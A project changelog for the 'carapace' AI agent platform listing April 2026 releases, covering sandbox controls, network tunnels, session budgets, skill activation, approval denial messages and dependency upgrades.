- 💄 ui: refine knowledge archive status badge
  ([`dfa499e`](https://github.com/thiesgerken/carapace/commit/dfa499ebc38ee8d4ed783e51fc217dec9a72ea2e))

- 💄 ui: compact session header controls
  ([`ec02201`](https://github.com/thiesgerken/carapace/commit/ec022016c82e69df29ae4b14b8237e4ea7b4bb44))

- 💄 ui: show knowledge save and private state
  ([`840e018`](https://github.com/thiesgerken/carapace/commit/840e0184c9448e3f512ada9c395f3dc878dd54bb))

### Other


- 📝 docs: explain archived session snapshots in prompt
  ([`d1099e6`](https://github.com/thiesgerken/carapace/commit/d1099e64f92198143f03b4ac5107268bbc669ef3))

- fix tests
  ([`5240f7b`](https://github.com/thiesgerken/carapace/commit/5240f7b810bbf327472a773cbeddbde3dd7fc54b))

- 📝 docs: document session archive settings
  ([`e3ad42d`](https://github.com/thiesgerken/carapace/commit/e3ad42d91be0527cd517e745b64634f49f232a72))

### 🩹 Patches


- 🩹 fix: constrain chat layout shell
  ([`9d072e1`](https://github.com/thiesgerken/carapace/commit/9d072e1e9e871cc3347a6fdf6d37508c9a4bf524))

## v0.97.1 (2026-04-25)


### Other


- Merge pull request #96 from thiesgerken/renovate/pnpm-10.x
  ([`ca49371`](https://github.com/thiesgerken/carapace/commit/ca49371389c52da0ec3f619c38a9ff0e953104ab))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 10.33.1
  ([`ca49371`](https://github.com/thiesgerken/carapace/commit/ca49371389c52da0ec3f619c38a9ff0e953104ab))

- ⬆️ chore: upgrade pnpm to 10.33.1
  ([`2915e20`](https://github.com/thiesgerken/carapace/commit/2915e20b4ad5f2682c3581c5b7dd651e577b5798))

## v0.97.0 (2026-04-25)


### ✨ Features


- ✨ feat: show session message counts in sidebar
  ([`e397a37`](https://github.com/thiesgerken/carapace/commit/e397a3710610186d85fdb74690588283b2aa648c))

## v0.96.1 (2026-04-25)


### 🐛 Bug Fixes


- 🐛 fix: refresh sandbox state after first tool call
  ([`eb1f175`](https://github.com/thiesgerken/carapace/commit/eb1f1752c67f084d9feddf86084304ed07312744))

## v0.96.0 (2026-04-25)


### ✨ Features


- ✨ feat: install node v24 in sandbox image
  ([`47cbc02`](https://github.com/thiesgerken/carapace/commit/47cbc02175e6298e5418ffd96fa01da1544d5d4b))

  Co-authored-by: Copilot <copilot@github.com>

### Other


- docs: add guidance for handling generated credential files in .gitignore
  ([`d940bdf`](https://github.com/thiesgerken/carapace/commit/d940bdf0b86ae175f0aa7ab66a83a092f7b918f2))

## v0.95.0 (2026-04-25)


### ✨ Features


- ✨ feat: support absolute https proxy requests
  ([`2773231`](https://github.com/thiesgerken/carapace/commit/2773231d7e78ca63e7da1fc06e418d859344c6a0))

### Other


- docs: update skill documentation for clarity and practical guidance
  ([`926329b`](https://github.com/thiesgerken/carapace/commit/926329b7b1b10c82f2303bf2b77ef6fe041a50c9))

  Co-authored-by: Copilot <copilot@github.com>

## v0.94.3 (2026-04-24)


### 🐛 Bug Fixes


- 🐛 fix: require explicit sandbox owner in k8s
  ([`5642e20`](https://github.com/thiesgerken/carapace/commit/5642e203e5293f3cef86b0a83408152223415d7e))

### Other


- docs: better bundled example skill
  ([`f845b70`](https://github.com/thiesgerken/carapace/commit/f845b701278dab52e8f99c30ac3ba372b5ab83e1))

## v0.94.2 (2026-04-24)


### 🐛 Bug Fixes


- 🐛 docs: tell agent to put less docs into SKILL.md
  ([`b76fa55`](https://github.com/thiesgerken/carapace/commit/b76fa55a2972ddb917fb8333bed2bf677b5d6ebc))

### Other


- remove depends from docker-compose
  ([`4c90f29`](https://github.com/thiesgerken/carapace/commit/4c90f2909da4cb95c5a05144cba5b882fe2128b2))

- refactor roadmap: reorganize sections and remove outdated items
  ([`3a7bfe0`](https://github.com/thiesgerken/carapace/commit/3a7bfe069a5a0728fdcd2dc496bc21859b99cc97))

## v0.94.1 (2026-04-24)


### ⬆️ Dependencies


- ⬆️Merge pull request #82 from thiesgerken/renovate/major-eslint-monorepo
  ([`9074725`](https://github.com/thiesgerken/carapace/commit/9074725a1df320c2a963785892c7bbbe292461cc))

- ⬆️ chore: upgrade eslint to 10.2.1
  ([`9074725`](https://github.com/thiesgerken/carapace/commit/9074725a1df320c2a963785892c7bbbe292461cc))

- ⬆️ chore: upgrade eslint to 10.2.1
  ([`d0f2cd9`](https://github.com/thiesgerken/carapace/commit/d0f2cd9ab194e9b589658bc2ae6e71549d364fcd))

### Other


- fix lint errors
  ([`b23086f`](https://github.com/thiesgerken/carapace/commit/b23086f495b822c9e7867a917390fe733f369f75))

## v0.94.0 (2026-04-24)


### ✨ Features


- ✨Merge pull request #95 from thiesgerken/feat/sandbox-power-controls
  ([`eff3442`](https://github.com/thiesgerken/carapace/commit/eff3442dc50ec92f8de2392cae78a253c670255a))

- ✨ feat: Add sandbox start and scale-down controls
  ([`eff3442`](https://github.com/thiesgerken/carapace/commit/eff3442dc50ec92f8de2392cae78a253c670255a))

- ✨ feat: add sandbox start and scale-down controls
  ([`0cac29f`](https://github.com/thiesgerken/carapace/commit/0cac29fa73ee4599b64697b6fb644c93fb9fc6cf))

### 🐛 Bug Fixes


- 🐛 fix: avoid false no-storage sandbox label
  ([`7686e53`](https://github.com/thiesgerken/carapace/commit/7686e533dcf2f7fed3c3d97706c566e8d3b8fc05))

### Other


- Merge remote-tracking branch 'origin/main' into feat/sandbox-power-controls
  ([`83c65aa`](https://github.com/thiesgerken/carapace/commit/83c65aaf0dbddac0e2f61004f01e6dbb1e467a8a))

- Merge branch 'main' into feat/sandbox-power-controls
  ([`b8712bf`](https://github.com/thiesgerken/carapace/commit/b8712bf37ebb250742b437362fc70fc703dda64d))

- fix: remove unnecessary storage presence message in sandboxStorageLabel
  ([`5b13f23`](https://github.com/thiesgerken/carapace/commit/5b13f236eea2ea2a9fc9a68363832bc7d2f990e1))

- fix alignment
  ([`01c6016`](https://github.com/thiesgerken/carapace/commit/01c601630d5fb5bcfb2d2939919c45ebd267a8a4))

- remove fallback label
  ([`b74e5b9`](https://github.com/thiesgerken/carapace/commit/b74e5b92c93d654da3f8d531de7650f75b617425))

## v0.93.2 (2026-04-24)


### ⬆️ Dependencies


- ⬆️Merge pull request #87 from thiesgerken/renovate/pin-dependencies
  ([`60acb83`](https://github.com/thiesgerken/carapace/commit/60acb833e5b3bfbd77c7315108dbc4d92105785f))

- ⬆️ chore: Pin dependencies
  ([`60acb83`](https://github.com/thiesgerken/carapace/commit/60acb833e5b3bfbd77c7315108dbc4d92105785f))

- ⬆️ chore: Pin dependencies
  ([`f1d8766`](https://github.com/thiesgerken/carapace/commit/f1d876611a72c819a0759311fe00241a11dcab64))

### Other


- chore: add package rules to disable digest pinning for Helm chart values
  ([`74a9d6a`](https://github.com/thiesgerken/carapace/commit/74a9d6ada7cfbeb67b54aa0ad3e21c2392168683))

  Co-authored-by: Copilot <copilot@github.com>

## v0.93.1 (2026-04-24)


### Other


- Merge pull request #93 from thiesgerken/renovate/debian-13.x
  ([`93c6bd5`](https://github.com/thiesgerken/carapace/commit/93c6bd5c150351176aa08199008e939604eb31e2))

- Merge pull request #92 from thiesgerken/renovate/astral-sh-setup-uv-8.x
  ([`6b82a6d`](https://github.com/thiesgerken/carapace/commit/6b82a6dfb5ef6f5ac2fe72da6ae1945a10c4a816))

### ⬆️ Dependencies


- ⬆️ chore: upgrade debian Docker tag to trixie-20260421
  ([`93c6bd5`](https://github.com/thiesgerken/carapace/commit/93c6bd5c150351176aa08199008e939604eb31e2))

- ⬆️ chore: upgrade debian Docker tag to trixie-20260421
  ([`f2064ef`](https://github.com/thiesgerken/carapace/commit/f2064eff706748a2ffcc83b5b8fc1ef9006cb6df))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v8.1.0
  ([`6b82a6d`](https://github.com/thiesgerken/carapace/commit/6b82a6dfb5ef6f5ac2fe72da6ae1945a10c4a816))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v8.1.0
  ([`f3184ab`](https://github.com/thiesgerken/carapace/commit/f3184ab3561bb3aa8c1c23cf0f7dc65ee2247bee))

## v0.93.0 (2026-04-24)


### ✨ Features


- ✨ feat: show pending sandbox state during startup
  ([`ec39ed8`](https://github.com/thiesgerken/carapace/commit/ec39ed85da484bf0942182eb5c6795695100856c))

### ⚡ Performance


- ⚡ perf: cache sandbox snapshots and skip message counts by default
  ([`c488d96`](https://github.com/thiesgerken/carapace/commit/c488d96a115e0a8920cd913243aa7ccd86e0a2da))

## v0.92.0 (2026-04-24)


### ✨ Features


- ✨Merge pull request #94 from thiesgerken/feat/sandbox-status-and-wipe
  ([`36153d2`](https://github.com/thiesgerken/carapace/commit/36153d26efc25319c769cc2dd8d87f94c87a81b5))

- ✨ Add sandbox status and wipe controls
  ([`36153d2`](https://github.com/thiesgerken/carapace/commit/36153d26efc25319c769cc2dd8d87f94c87a81b5))

- ✨ feat: persist sandbox startup state
  ([`3062af8`](https://github.com/thiesgerken/carapace/commit/3062af8dca0c7397cc07f4d728880a5ab04f40e7))

- ✨ feat: add sandbox status and wipe controls
  ([`2cffd6f`](https://github.com/thiesgerken/carapace/commit/2cffd6fa28a6e782bcfdd8a62c097d9dd3b76e42))

### ♻️ Refactoring


- ♻️ refactor: remove unused _workspace_path method from SandboxManager
  ([`65e9737`](https://github.com/thiesgerken/carapace/commit/65e9737af65c1c34222997a2fce5daedfa5409e4))

- ♻️ refactor: simplify sandbox file ops
  ([`42d67dc`](https://github.com/thiesgerken/carapace/commit/42d67dc4bfb395d5ba2083aec6e9c045086cc76c))

- ♻️ refactor: delegate sandbox cleanup selection
  ([`729af84`](https://github.com/thiesgerken/carapace/commit/729af84b934ef215045da6aac65e4adf6dd873ee))

- ♻️ refactor: refresh sandbox once per turn
  ([`573b4f7`](https://github.com/thiesgerken/carapace/commit/573b4f7076c42a04f9cdebc9b7c73de9714fbad0))

- ♻️ refactor: keep sandbox runtime contract strict
  ([`cb1f11d`](https://github.com/thiesgerken/carapace/commit/cb1f11d98bb5e30f7349f14a628a277fead0818b))

### 🐛 Bug Fixes


- 🐛 fix: harden sandbox refresh follow-ups
  ([`e1b52de`](https://github.com/thiesgerken/carapace/commit/e1b52de249486fc52a318ed6f32839fac3da081f))

- 🐛 fix: avoid blocking on sandbox snapshot refresh
  ([`fe690e1`](https://github.com/thiesgerken/carapace/commit/fe690e118683ae8b33c7bae43cf3ae15e5fe13ae))

- 🐛 fix: fully clear sandbox storage on reset
  ([`216775a`](https://github.com/thiesgerken/carapace/commit/216775ae45a2f96aa9abc3e14118369735d6e395))

- 🐛 fix: polish sandbox status display
  ([`4411247`](https://github.com/thiesgerken/carapace/commit/4411247c12c224f2f1dfd42bc46d821bf140419f))

- 🐛 bugfixes
  ([`768ad9e`](https://github.com/thiesgerken/carapace/commit/768ad9e894376505d05c5f83d0737da7873b4de5))

- 🐛 fix: use df for sandbox volume usage
  ([`c608b95`](https://github.com/thiesgerken/carapace/commit/c608b951bea618255a9746b4f2eb8d58a7c51fac))

- 🐛 fix: stop sandbox live remeasurement
  ([`92d5c01`](https://github.com/thiesgerken/carapace/commit/92d5c01e46f5c83876dfb256ec5bfea028614852))

- 🐛 fix: restore sandbox test compatibility
  ([`d4ec04d`](https://github.com/thiesgerken/carapace/commit/d4ec04de5f9827d04046688ef74998a285d8c7ab))

- 🐛 fix: address sandbox PR review comments
  ([`acada52`](https://github.com/thiesgerken/carapace/commit/acada52023d8749f8e2679ccea8477058ec3847f))

## v0.91.0 (2026-04-23)


### ✨ Features


- ✨ feat: warn when exec references skill dirs without context
  ([`692c6be`](https://github.com/thiesgerken/carapace/commit/692c6be934a5f62605f78da710b500422c8bb34a))

## v0.90.4 (2026-04-22)


### 🐛 Bug Fixes


- 🐛 fix: ensure links in markdown open in a new tab
  ([`c753695`](https://github.com/thiesgerken/carapace/commit/c753695023eb316e9238d6b27972f22e6edf1500))

## v0.90.3 (2026-04-21)


### 🐛 Bug Fixes


- 🐛 fix thinking timing for tool call only responses
  ([`1ff4cd0`](https://github.com/thiesgerken/carapace/commit/1ff4cd0679887c1161a8daaee105e4cfd8beb327))

## v0.90.2 (2026-04-21)


### 🐛 Bug Fixes


- 🐛 fix: lazily restore sandbox session tokens
  ([`dd2a209`](https://github.com/thiesgerken/carapace/commit/dd2a209b57be5f107a1b8810d591ebc025419153))

## v0.90.1 (2026-04-21)


### 🐛 Bug Fixes


- 🐛 fix: regressions that were introduced during the thinking refactor
  ([`b8d1163`](https://github.com/thiesgerken/carapace/commit/b8d11630084b0528025f8a66d2d43ce4cb70017a))

## v0.90.0 (2026-04-21)


### ✨ Features


- ✨Merge pull request #91 from thiesgerken/feat/persist-llm-activity-timing
  ([`cf82cf0`](https://github.com/thiesgerken/carapace/commit/cf82cf0a5661fb83ff03559000fdb12759c73c35))

- ✨ feat: Track persisted LLM activity timing
  ([`cf82cf0`](https://github.com/thiesgerken/carapace/commit/cf82cf0a5661fb83ff03559000fdb12759c73c35))

- ✨ feat: track persisted LLM activity
  ([`6a35e68`](https://github.com/thiesgerken/carapace/commit/6a35e68adb541a5b5de1afaf5c57dbd7c15ba5e1))

### 💄 UI/UX


- 💄 style: label thinking phase
  ([`69667eb`](https://github.com/thiesgerken/carapace/commit/69667eb852f6c2d9222a1c7cadffeff2ca274d70))

### 🐛 Bug Fixes


- 🐛 fix: restore waiting fallback
  ([`77cfa3c`](https://github.com/thiesgerken/carapace/commit/77cfa3c860dde7d6fc11eaf8fb25167edf1a8072))

- 🐛 fix: satisfy React purity lint
  ([`537859a`](https://github.com/thiesgerken/carapace/commit/537859a1421eeca8465957a2fb06f1c2aa9e06a9))

### Other


- cleanup roadmap
  ([`226fc73`](https://github.com/thiesgerken/carapace/commit/226fc7393094481f904edbf569802f92b5700bfb))

## v0.89.0 (2026-04-20)


### ✨ Features


- ✨ Improve tool-call feedback during sentinel review
  ([`c46346d`](https://github.com/thiesgerken/carapace/commit/c46346df841ea0f0b70201e613fc7ff5f68710cb))

### 🐛 Bug Fixes


- 🐛 fix: stream tool activity before sentinel decisions
  ([`c46346d`](https://github.com/thiesgerken/carapace/commit/c46346df841ea0f0b70201e613fc7ff5f68710cb))

- 🐛 fix: address tool feedback review comments
  ([`c46346d`](https://github.com/thiesgerken/carapace/commit/c46346df841ea0f0b70201e613fc7ff5f68710cb))

- 🐛 fix: stabilize tool and thinking feedback
  ([`c46346d`](https://github.com/thiesgerken/carapace/commit/c46346df841ea0f0b70201e613fc7ff5f68710cb))

## v0.88.9 (2026-04-20)


### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`8dbd1ab`](https://github.com/thiesgerken/carapace/commit/8dbd1ab3567e1efb10d32e0c50a646e40971482c))

- ⬆️ chore: Lock file maintenance
  ([`8dbd1ab`](https://github.com/thiesgerken/carapace/commit/8dbd1ab3567e1efb10d32e0c50a646e40971482c))

### 🐛 Bug Fixes


- 🐛 make linter happy
  ([`8dbd1ab`](https://github.com/thiesgerken/carapace/commit/8dbd1ab3567e1efb10d32e0c50a646e40971482c))

  ---------

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

  Co-authored-by: Thies Gerken <thies.gerken@lector.ai>

## v0.88.8 (2026-04-19)


### 🐛 Bug Fixes


- 🐛 fix: trace sentinel tool calls
  ([`05a4640`](https://github.com/thiesgerken/carapace/commit/05a464031e22cd3a5f1032bd4e3446cef8d8160a))

## v0.88.7 (2026-04-19)


### 🐛 Bug Fixes


- 🐛 force a tool output for sentinel
  ([`d39a3f7`](https://github.com/thiesgerken/carapace/commit/d39a3f780d16a55262abcc96182d270118f79ec1))

## v0.88.6 (2026-04-19)


### 🐛 Bug Fixes


- 🐛 fix: improve agent loop diagnostics
  ([`011c404`](https://github.com/thiesgerken/carapace/commit/011c404ae7d77913fff9467516363ad5f714ee71))

## v0.88.5 (2026-04-19)


### ⬆️ Dependencies


- ⬆️ chore: relock
  ([`7e8e806`](https://github.com/thiesgerken/carapace/commit/7e8e806f555c44d5761284833fc6d5b0499f38a9))

## v0.88.4 (2026-04-19)


### 🐛 Bug Fixes


- 🐛 prevent sentinel from going into an endless loop reading the same files over and over again
  ([`b0b9146`](https://github.com/thiesgerken/carapace/commit/b0b9146e3517ec4d035b16a8f570e9ae6f950339))

## v0.88.3 (2026-04-19)


### ⬆️ Dependencies


- ⬆️ chore: Allow zero version in semantic release configuration
  ([`f1f56f8`](https://github.com/thiesgerken/carapace/commit/f1f56f82b46f84b6314f1a4b2049c07d8d607c1b))

- ⬆️ chore: Lock file maintenance
  ([`5ef05b6`](https://github.com/thiesgerken/carapace/commit/5ef05b694304771a29c7376fa1b3f242ef802368))

- ⬆️ chore: Lock file maintenance
  ([`5ef05b6`](https://github.com/thiesgerken/carapace/commit/5ef05b694304771a29c7376fa1b3f242ef802368))

- ⬆️ chore: upgrade azure/setup-helm action to v5
  ([`7d20f92`](https://github.com/thiesgerken/carapace/commit/7d20f927ea9fb50d32f2fd450065384636d96e94))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- ⬆️ chore: upgrade alpine Docker tag to v3.23
  ([`3c47814`](https://github.com/thiesgerken/carapace/commit/3c47814b4f27f45e9536407f953693d6bfab424b))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- ⬆️ chore: upgrade python-semantic-release/python-semantic-release action to v10
  ([`aa713af`](https://github.com/thiesgerken/carapace/commit/aa713af043be9518aad4dfd479b281a3b9005de3))

### Other


- restore correct version
  ([`05aeec9`](https://github.com/thiesgerken/carapace/commit/05aeec9cede5e41dea34e97bafae544914bb496f))

- Update ghcr.io/astral-sh/uv Docker digest to 240fb85
  ([`78b2af3`](https://github.com/thiesgerken/carapace/commit/78b2af3cf3162276c0f00cdab9ca23114e3d7a99))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- Update dependency node to v24
  ([`88726b5`](https://github.com/thiesgerken/carapace/commit/88726b56befc219191dfb14abc7985d6c5e5538f))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- Update pnpm to v10.33.0
  ([`022657a`](https://github.com/thiesgerken/carapace/commit/022657a2e82dfc8481eb9977aee3f8a325feabf9))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- Update debian Docker tag to trixie-20260406
  ([`357c501`](https://github.com/thiesgerken/carapace/commit/357c5019c47ba72d3e4bacc2676262b3f8402398))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- Update dependency diff to v9
  ([`17c6487`](https://github.com/thiesgerken/carapace/commit/17c648702c5ea90c82b0204e5b1f352df4674c80))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- Update dependency rich to v15
  ([`a3fc394`](https://github.com/thiesgerken/carapace/commit/a3fc39448919c06b6a7f057624619e0b170d6457))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- Update pnpm/action-setup action to v6
  ([`6ae46a6`](https://github.com/thiesgerken/carapace/commit/6ae46a6abf5ed20540f36f86fb54c6e532ba6e90))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- Merge pull request #86 from thiesgerken/renovate/python-semantic-release-python-semantic-release-10.x
  ([`aa713af`](https://github.com/thiesgerken/carapace/commit/aa713af043be9518aad4dfd479b281a3b9005de3))

- Update python-semantic-release/python-semantic-release action to v10
  ([`15b3bd4`](https://github.com/thiesgerken/carapace/commit/15b3bd480744dc3e29d3be59d4ce6fd42f84ae54))

- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`574912e`](https://github.com/thiesgerken/carapace/commit/574912e297602836878113b0397fe54fd2dcabf7))

### 🐛 Bug Fixes


- 🐛 make linter happy
  ([`5ef05b6`](https://github.com/thiesgerken/carapace/commit/5ef05b694304771a29c7376fa1b3f242ef802368))

  ---------

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

  Co-authored-by: Thies Gerken <thies.gerken@lector.ai>

## v0.88.2 (2026-04-19)


### Other


- chore: update renovate configuration to extend best practices and enable lock file maintenance
  ([`b203daf`](https://github.com/thiesgerken/carapace/commit/b203daf3940bfbe5fe4cb58f059891772a10ed21))

- chore: update renovate configuration to set PR limits
  ([`ffdd4d3`](https://github.com/thiesgerken/carapace/commit/ffdd4d315280c9e4711547d7189ae38011454a44))

- Merge pull request #69 from thiesgerken/renovate/configure
  ([`75c5432`](https://github.com/thiesgerken/carapace/commit/75c5432bd80980851148744d8c4aaf1c2b34bc98))

  Configure Renovate

- Add renovate.json
  ([`9b64da6`](https://github.com/thiesgerken/carapace/commit/9b64da6d8be935dc2d8fb20845e6df47b2f3ab2e))

### ⬆️ Dependencies


- ⬆️ chore: configure renovate gitmoji commits
  ([`6c9dfdd`](https://github.com/thiesgerken/carapace/commit/6c9dfddb3f817dbb7ea5550807eb696d4e3505f8))

## v0.88.1 (2026-04-19)


### 🐛 Bug Fixes


- 🐛 fix tunneling wait cmd
  ([`450ae2e`](https://github.com/thiesgerken/carapace/commit/450ae2ee8c8bd260abd9b8b030ac0f74e6175722))

## v0.88.0 (2026-04-19)


### ✨ Features


- ✨Merge pull request #68 from thiesgerken/feat/exec-scoped-network-tunnels
  ([`6ffbcd4`](https://github.com/thiesgerken/carapace/commit/6ffbcd46e000a2fcc295c3640050c2d00b9201a3))

- ✨Add exec-scoped network tunnels for skill contexts
  ([`6ffbcd4`](https://github.com/thiesgerken/carapace/commit/6ffbcd46e000a2fcc295c3640050c2d00b9201a3))

- ✨ feat: add exec-scoped network tunnels
  ([`05655ce`](https://github.com/thiesgerken/carapace/commit/05655ce56a827c0bde93b0b81eb8cc424b267b1d))

### 🐛 Bug Fixes


- 🐛 fix: address remaining tunnel review issues
  ([`a76ebc5`](https://github.com/thiesgerken/carapace/commit/a76ebc510be6d2b688158cd4cb12233a05760127))

- 🐛 fix: harden tunnel startup and cancelled turn persistence
  ([`766951a`](https://github.com/thiesgerken/carapace/commit/766951aee9ac57cc0d1c6417e263eafce441eb08))

- 🐛 fix: preserve tunnel helper escapes
  ([`3f9f622`](https://github.com/thiesgerken/carapace/commit/3f9f622ab97aa6df732883ef06b127c3081ec00a))

- 🐛 fix: stabilize tunnel startup pid handling
  ([`8002c59`](https://github.com/thiesgerken/carapace/commit/8002c59ec4ee599bb560cdd295a9efd4b74b4a1c))

- 🐛 fix: address tunnel review issues
  ([`507fda4`](https://github.com/thiesgerken/carapace/commit/507fda4afdab4fe2aef2da4ffd12c3749b25c1dd))

## v0.87.0 (2026-04-18)


### ✨ Features


- ✨Merge pull request #67 from thiesgerken/feat/skill-activation-providers
  ([`d459314`](https://github.com/thiesgerken/carapace/commit/d459314ffb7a0fd47e8972c53f574bd54925bb73))

- ✨ feat: add provider-based skill activation
  ([`d459314`](https://github.com/thiesgerken/carapace/commit/d459314ffb7a0fd47e8972c53f574bd54925bb73))

- ✨ feat: add provider-based skill activation
  ([`0441d7b`](https://github.com/thiesgerken/carapace/commit/0441d7ba91591e653c0bda37f104a51ec3dbe367))

### Other


- 📝 docs: clarify setup.sh proxy bypass
  ([`2ed8453`](https://github.com/thiesgerken/carapace/commit/2ed8453bb9ae1d468e344d69e09110c934da9150))

- 🔥 remove dead code
  ([`63f8907`](https://github.com/thiesgerken/carapace/commit/63f89072b450e2e351310082b2ee8b70f0c2b7d4))

- Revert "🐛 fix: keep usage shape estimation offline"
  ([`54f77aa`](https://github.com/thiesgerken/carapace/commit/54f77aa2628ef0f96ec51dcce6c5b15c2333e3e1))

  This reverts commit 88d39316ce14d940ac6c9023b9c9112b15c7c1ca.

- 📝 docs: extend example skill providers
  ([`5991089`](https://github.com/thiesgerken/carapace/commit/5991089c4b31538ce0fc155bb47b9a1f69cff1cf))

- 📝 docs: document skill activation providers
  ([`bba1f5d`](https://github.com/thiesgerken/carapace/commit/bba1f5da129893690f0566a10d8eb4e0beecf115))

### ♻️ Refactoring


- ♻️ refactor: clean legacy skill setup paths
  ([`b477e01`](https://github.com/thiesgerken/carapace/commit/b477e013d8cac0b46ab9387c5817fd468f1cb4ed))

- ♻️ refactor: simplify node skill activation selection
  ([`96afdc5`](https://github.com/thiesgerken/carapace/commit/96afdc539d77b82483b489c5a16c333981806c60))

- ♻️ refactor: update asyncio usage in SandboxManager
  ([`cf5d55a`](https://github.com/thiesgerken/carapace/commit/cf5d55abfbacbbd0c6cd6a659057625a45eafb7f))

- ♻️ refactor: simplify activation providers
  ([`e5b6066`](https://github.com/thiesgerken/carapace/commit/e5b6066c1435fdf0adfa2aa0f4da0febd553b646))

- ♻️ refactor: split sandbox manager internals
  ([`20f13e5`](https://github.com/thiesgerken/carapace/commit/20f13e5e3b9ecccd62c35a5f6c2a1d867e046780))

### 🐛 Bug Fixes


- 🐛 fix: harden skill activation restore
  ([`aa54ce8`](https://github.com/thiesgerken/carapace/commit/aa54ce89c7972c482b292d7d9b5213824ea863dc))

- 🐛 fix: keep usage shape estimation offline
  ([`88d3931`](https://github.com/thiesgerken/carapace/commit/88d39316ce14d940ac6c9023b9c9112b15c7c1ca))

## v0.86.0 (2026-04-18)


### ✨ Features


- ✨Merge pull request #66 from thiesgerken/feat/session-budgets
  ([`a87a26e`](https://github.com/thiesgerken/carapace/commit/a87a26e1e98d7ff7ecf41bb579d53ca20b611a3a))

- ✨ feat: Add session budgets and budget gauges
  ([`a87a26e`](https://github.com/thiesgerken/carapace/commit/a87a26e1e98d7ff7ecf41bb579d53ca20b611a3a))

- ✨ feat: add session budgets and gauges
  ([`33d059f`](https://github.com/thiesgerken/carapace/commit/33d059f1067f72c908266611316f1633f1c31426))

### 🐛 Bug Fixes


- 🐛 fix: address budget review comments
  ([`6063faf`](https://github.com/thiesgerken/carapace/commit/6063fafc9dbbee24acfa7427050aa183c914db38))

- 🐛 fix: refresh usage after title generation
  ([`87c514e`](https://github.com/thiesgerken/carapace/commit/87c514ec8b33072be201288aa0ee8690787d344e))

- 🐛 fix: use cost_usd for session budgets
  ([`6386a64`](https://github.com/thiesgerken/carapace/commit/6386a646582ee72c7b90038de777d8527cc7177b))

### Other


- remove item from roadmap
  ([`de6011b`](https://github.com/thiesgerken/carapace/commit/de6011bd2ddc8dcf75a67bc3dc4c92a3ba9c1a3a))

- ✅ test: configure matrix budget mock
  ([`16baedc`](https://github.com/thiesgerken/carapace/commit/16baedc91422d9f35b0b2e751508d7fd82ac507f))

## v0.85.0 (2026-04-17)


### ✨ Features


- ✨Merge pull request #65 from thiesgerken/feat/approval-denial-messages
  ([`3800e31`](https://github.com/thiesgerken/carapace/commit/3800e31c7adbcb71c8401f5d01f82406313b9405))

- ✨ Add denial messages to approval flows
  ([`3800e31`](https://github.com/thiesgerken/carapace/commit/3800e31c7adbcb71c8401f5d01f82406313b9405))

- ✨ improve system prompt for testing
  ([`d047028`](https://github.com/thiesgerken/carapace/commit/d04702840f3a7019420f98bda162f5d54230acb1))

- ✨ feat: add approval denial messages
  ([`b509cf8`](https://github.com/thiesgerken/carapace/commit/b509cf8fd0496ec2d57097b66325a16941199e08))

### 🐛 Bug Fixes


- 🐛 fix: preserve credential denial attribution
  ([`1609be2`](https://github.com/thiesgerken/carapace/commit/1609be26c4544b51dfd53c4beb8422d66a1a55ba))

### Other


- 🧹 chore: remove unused approval message field
  ([`20ca63e`](https://github.com/thiesgerken/carapace/commit/20ca63ef35cea68310d7f4d7602fc6c7166f9ab4))

### ♻️ Refactoring


- ♻️ refactor: unify approval note handling
  ([`b290672`](https://github.com/thiesgerken/carapace/commit/b290672cfb030625082b99a0efb918e6e561843d))

### 💄 UI/UX


- 💄 polish: refine denial approval UI
  ([`4487d72`](https://github.com/thiesgerken/carapace/commit/4487d7239303471f939789604fafd06762fc6903))

### 🩹 Patches


- 🩹 fix: restore pytest suite
  ([`b75cd93`](https://github.com/thiesgerken/carapace/commit/b75cd9386c594415a0deb01204630019bda2d4c9))

## v0.84.3 (2026-04-16)


### ⬆️ Dependencies


- ⬆️ chore: relock backend
  ([`839d3a7`](https://github.com/thiesgerken/carapace/commit/839d3a772ca0903914fa8bbe78622326a9cda167))

## v0.84.2 (2026-04-15)


### 🐛 Bug Fixes


- 🐛 fix: re-fetch skill credentials from vault on cache miss
  ([`78079f9`](https://github.com/thiesgerken/carapace/commit/78079f959a368a5dd29c8a9308f3194547d360c6))

  After a backend restart the in-memory credential cache is empty, causing exec with skill contexts to skip credential injection. Instead of warning and giving up, re-fetch from the vault and repopulate the cache on the spot.

### Other


- 📝 docs: update carapace.yaml section in SKILL.md for clarity and optionality
  ([`a137257`](https://github.com/thiesgerken/carapace/commit/a1372570eb522f6a7b228533e296f0043e412af7))

## v0.84.1 (2026-04-14)


### 🐛 Bug Fixes


- 🐛 fix: add missing tool_id/parent_tool_id to frontend HistoryMessage type
  ([`ae617dd`](https://github.com/thiesgerken/carapace/commit/ae617dd6a4c5479fb39b23f2c5f722fc733f815c))

## v0.84.0 (2026-04-14)


### ✨ Features


- ✨ feat: nest auxiliary tool calls under parent tool in UI
  ([`ecb9048`](https://github.com/thiesgerken/carapace/commit/ecb9048a0e1bcf66192fd4f97a060b9233f53b06))

  - Add tool_id/parent_tool_id to ToolCallInfo and HistoryMessage
  - Track current_parent_tool_id in SessionSecurity context
  - Generate UUIDs per tool call, thread parent ID to credential/domain/push callbacks
  - Frontend groups child events under parent in both history and real-time
  - Render nested auxiliary badges (credential_access, proxy_domain, git_push) inside parent
  - Add max-height constraint to exec terminal output block
  - Update ROADMAP (credential access entry completed)

## v0.83.0 (2026-04-13)


### Other


- more small improvements to tool call badge
  ([`b62f1ed`](https://github.com/thiesgerken/carapace/commit/b62f1ed8e88bf4b5f4f1460924e8867ef8c47629))

